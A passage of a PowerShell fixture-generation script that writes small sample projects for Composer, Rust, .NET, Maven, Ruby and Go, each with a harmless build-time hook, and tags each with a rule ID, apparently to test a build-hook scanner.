    Write-RwText $id 'composer.json' (New-RwComposerJson 'pcg/sample-re02' ($reqMono + ',' + $nl + '  "repositories": [' + $nl + '    { "type": "composer", "url": "https://packages.example" }' + $nl + '  ]'))
    Add-RwRec $id 'composer' 'RE' @('R-SRC-03') 'info'

    # ================= lightly flagged ecosystems =================

    $id = 'rw-rust-rx-01'
    Write-RwText $id 'Cargo.toml' ('[package]' + $nl + 'name = "pcg-sample"' + $nl + 'version = "0.1.0"' + $nl + 'edition = "2021"' + $nl)
    Write-RwText $id 'build.rs' ('fn main() {' + $nl + '    println!("cargo:rerun-if-changed=build.rs");' + $nl + '}' + $nl)
    Write-RwText $id 'src/main.rs' ('fn main() {}' + $nl)
    Add-RwRec $id 'rust' 'RX' @('R-LITE-01') 'info'

    $id = 'rw-dotnet-rx-01'
    Write-RwText $id 'Pcg.Sample.csproj' ('<Project Sdk="Microsoft.NET.Sdk">' + $nl + '  <PropertyGroup><TargetFramework>net8.0</TargetFramework></PropertyGroup>' + $nl + '</Project>' + $nl)
    Write-RwText $id 'build/Pcg.Sample.targets' ('<Project>' + $nl + '  <Target Name="PcgSampleNote" BeforeTargets="Build">' + $nl + '    <Message Text="sample" />' + $nl + '  </Target>' + $nl + '</Project>' + $nl)
    Add-RwRec $id 'dotnet' 'RX' @('R-LITE-02') 'info'

    $id = 'rw-java-rx-01'
    Write-RwText $id 'pom.xml' ('<project>' + $nl + '  <modelVersion>4.0.0</modelVersion>' + $nl + '  <groupId>test.example</groupId>' + $nl + '  <artifactId>pcg-sample</artifactId>' + $nl + '  <version>0.1.0</version>' + $nl +
        '  <build>' + $nl + '    <plugins>' + $nl + '      <plugin>' + $nl + '        <groupId>org.codehaus.mojo</groupId>' + $nl + '        <artifactId>exec-maven-plugin</artifactId>' + $nl + '        <version>3.1.0</version>' + $nl +
        '      </plugin>' + $nl + '    </plugins>' + $nl + '  </build>' + $nl + '</project>' + $nl)
    Add-RwRec $id 'java' 'RX' @('R-LITE-03') 'info'

    $id = 'rw-ruby-rx-01'
    Write-RwText $id 'Gemfile' ('source "https://rubygems.org"' + $nl + 'gemspec' + $nl)
    Write-RwText $id 'pcg_sample.gemspec' ('Gem::Specification.new do |spec|' + $nl + '  spec.name = "pcg_sample"' + $nl + '  spec.version = "0.1.0"' + $nl + '  spec.summary = "sample"' + $nl + '  spec.authors = ["sample"]' + $nl + '  spec.extensions = ["ext/pcg_sample/extconf.rb"]' + $nl + 'end' + $nl)
    Write-RwText $id 'ext/pcg_sample/extconf.rb' ('require "mkmf"' + $nl + 'create_makefile("pcg_sample")' + $nl)
    Add-RwRec $id 'ruby' 'RX' @('R-LITE-04') 'info'

    $id = 'rw-go-rx-01'
    Write-RwText $id 'go.mod' ('module example.test/pcgsample' + $nl + $nl + 'go 1.22' + $nl)
    Write-RwText $id 'gen.go' ('package main' + $nl + $nl + '//go:generate echo generating' + $nl + $nl + 'func main() {}' + $nl)
    Add-RwRec $id 'go' 'RX' @('R-LITE-05') 'info'

    return , ($recs.ToArray())
}
